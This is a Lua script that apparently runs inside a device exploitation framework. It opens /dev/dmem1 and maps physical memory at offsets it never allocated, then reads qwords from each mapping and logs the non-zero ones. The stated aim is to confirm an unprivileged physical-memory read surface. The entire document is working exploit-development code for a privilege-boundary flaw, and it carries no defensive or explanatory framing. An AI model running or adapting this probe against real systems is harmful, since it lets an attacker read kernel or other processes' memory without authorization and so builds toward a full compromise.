-- Scan the DMEM aperture via unowned mmap offsets (read-only). Find which offsets map (vs EPERM) and
-- which contain non-zero physical data we never allocated = unprivileged physical-DMEM read surface.
syscall.resolve({ getpid=20, open=5, ioctl=54, mmap=0x1dd, munmap=73, set_chicken_switches=0x283 })
local function num(x) if type(x)=="number" then return x end return x:tonumber() end
local function errs() if get_error_string then return tostring(get_error_string()) end return "?" end
local function p(...) print(string.format(...)) end
local SIZE=0x4000
local BAD=num(uint64("0xffffffffffffffff"))
local fd
local function mapP(off) return uint64(syscall.mmap(0,SIZE,3,0x0E000001,fd,off)) end
local function valid(a) return num(a)~=BAD and num(a)>0 end

function main()
  p("[SCAN] pid=%d", num(syscall.getpid()))
  num(syscall.set_chicken_switches(1))
  local pbuf=memory.alloc(0x20); memory.write_buffer(pbuf,"/dev/dmem1\0")
  fd=num(syscall.open(pbuf,2))
  local step = uint64("0x8000000")  -- 128MB
  local mapped,nz=0,0
  for i=0,47 do
    local off = step * i
    local va = mapP(off)
    if valid(va) then
      mapped=mapped+1
      local w0=memory.read_qword(va); local w1=memory.read_qword(va+8); local w2=memory.read_qword(va+0x1000)
      local hasnz = num(w0)~=0 or num(w1)~=0 or num(w2)~=0
      if hasnz then nz=nz+1; p("[SCAN] off=%-12s VA=%s [0]=%s [8]=%s [+0x1000]=%s", hex(off), hex(va), hex(w0), hex(w1), hex(w2)) end
      syscall.munmap(va, SIZE)
    end
  end
  p("[SCAN] offsets tried=48 mapped=%d nonzero=%d", mapped, nz)
  p("[SCAN] done")
end
main()
